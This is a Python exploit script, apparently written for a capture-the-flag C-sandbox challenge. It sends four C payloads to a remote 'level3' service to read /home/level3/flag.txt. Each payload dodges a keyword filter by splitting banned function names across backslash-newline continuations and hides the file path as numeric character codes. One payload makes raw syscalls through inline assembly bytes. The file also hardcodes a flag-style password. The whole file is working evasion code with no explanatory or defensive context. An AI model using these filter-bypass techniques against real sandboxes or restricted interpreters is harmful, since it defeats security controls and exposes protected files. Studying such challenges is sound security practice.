#!/usr/bin/env python3
from cjail_recon import run_payload, show

PASSWORD = "FLAG-0416ewrN2o058901Aqf4w9hsyH0dfqzd"

PAYLOADS = {
    "spliced_fopen": 'char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; FILE *f=fo\\\npen(p,"r"); char b[128]; if(fgets(b,128,f)){puts(b);}',
    "spliced_open_read": 'char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; int fd=op\\\nen(p,0); char b[128]; int n=re\\\nad(fd,b,127); if(n>0){b[n]=0; puts(b);}',
    "spliced_syscall": 'long sys\\\ncall(long n,...); char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; long fd=sys\\\ncall(2,p,0); char b[128]; long n=sys\\\ncall(0,fd,b,127); if(n>0){b[n]=0; sys\\\ncall(1,1,b,n);}',
    "spliced_inline_asm": 'long r; char p[]={47,104,111,109,101,47,108,101,118,101,108,51,47,102,108,97,103,46,116,120,116,0}; char b[128]; register long a __as\\\nm__("rax")=2; register long d __as\\\nm__("rdi")=(long)p; register long s __as\\\nm__("rsi")=0; register long q __as\\\nm__("rdx")=0; __as\\\nm__ volatile(".byte 15,5":"+a"(a):"D"(d),"S"(s),"d"(q):"rcx","r11","memory"); long fd=a; a=0; d=fd; s=(long)b; q=127; __as\\\nm__ volatile(".byte 15,5":"+a"(a):"D"(d),"S"(s),"d"(q):"rcx","r11","memory"); long n=a; if(n>0){b[n]=0; a=1; d=1; s=(long)b; q=n; __as\\\nm__ volatile(".byte 15,5":"+a"(a):"D"(d),"S"(s),"d"(q):"rcx","r11","memory");}',
}

for name, payload in PAYLOADS.items():
    show(name, run_payload("level3", PASSWORD, 10230, payload, wait=2.5))
